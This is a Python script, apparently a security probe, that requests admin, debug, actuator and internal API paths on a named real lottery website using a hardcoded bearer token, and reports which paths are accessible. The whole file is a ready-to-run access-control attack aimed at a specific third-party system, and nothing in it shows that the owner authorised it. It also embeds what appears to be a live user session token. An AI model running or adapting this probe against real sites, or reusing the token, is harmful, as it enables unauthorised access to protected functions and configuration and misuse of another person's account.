#!/usr/bin/env python3
"""
Test if admin endpoints are accessible with a normal user session (or no session)
"""
import requests

TOKEN    = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjk3NDMsIm9wZXJhdG9ySWQiOjEsInNpZCI6ImMyNzU1ODUwZmExNjNmNDU4NjdjNmVhZDBmMjcyOTJlZGFiNTk1NjVjNmE4NjE1YWU3NGUwZjFkNDdjMjhiNjMiLCJpYXQiOjE3NzQzNzIwMTYsImV4cCI6MTc3Njk2NDAxNn0.fB7NOUJ8ynDdLi7WYyOX7EjpqFa_hCsqBTLxUZgUxFo"
BASE     = "https://play.ilotto.co.zw"
HEADERS  = {
    "Authorization": f"Bearer {TOKEN}",
    "X-Requested-With": "XMLHttpRequest",
    "User-Agent": "Mozilla/5.0"
}
PATHS   = [
    "/admin", "/admin/", "/admin/users", "/admin/dashboard",
    "/api/admin", "/api/admin/users", "/api/admin/settings",
    "/api/v1/admin", "/api/v1/users/all", "/api/v1/draws/manage", "/api/v1/config",
    "/_debug", "/debug", "/actuator", "/actuator/env",
    "/api/internal", "/api/v1/admin", "/api/v2/admin",
]

print(f"[*] Testing {len(PATHS)} paths on {BASE}...")
for path in PATHS:
    url = BASE + path
    try:
        r = requests.get(url, headers=HEADERS, timeout=5, allow_redirects=False)
        if r.status_code in [200, 201]:
            print(f"[!!!] ACCESSIBLE: {url} ({r.status_code})")
        elif r.status_code in [301, 302]:
            print(f"[>>] Redirect: {url} -> {r.headers.get('Location')}")
        elif r.status_code == 403:
            print(f"[403] Forbidden: {url}")
        else:
            # print(f"[-] {url} ({r.status_code})")
            pass
    except Exception as e:
        print(f"[-] Error testing {url}: {e}")
